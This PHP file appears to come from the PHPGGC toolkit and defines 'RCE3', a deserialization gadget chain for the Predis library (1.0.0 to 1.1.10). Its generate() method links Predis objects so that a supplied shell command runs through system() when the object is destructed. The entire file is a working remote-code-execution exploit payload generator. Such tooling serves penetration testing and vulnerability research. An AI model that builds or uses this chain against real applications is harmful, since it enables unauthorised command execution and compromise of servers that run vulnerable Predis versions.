<?php

namespace GadgetChain\Predis;

class RCE3 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '1.0.0 <= 1.1.10';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The command runs through system(). An exception is thrown after it has run.';

    public function generate(array $parameters)
    {
        $loop = new \Predis\PubSub\DispatcherLoop($parameters['command']);
        $processor = new \Predis\Command\Processor\KeyPrefixProcessor([$loop, 'run']);
        $profile = new \Predis\Profile\RedisVersion300($processor);
        $client = new \Predis\Client($profile);

        return new \Predis\Response\Iterator\MultiBulkTuple($client);
    }
}
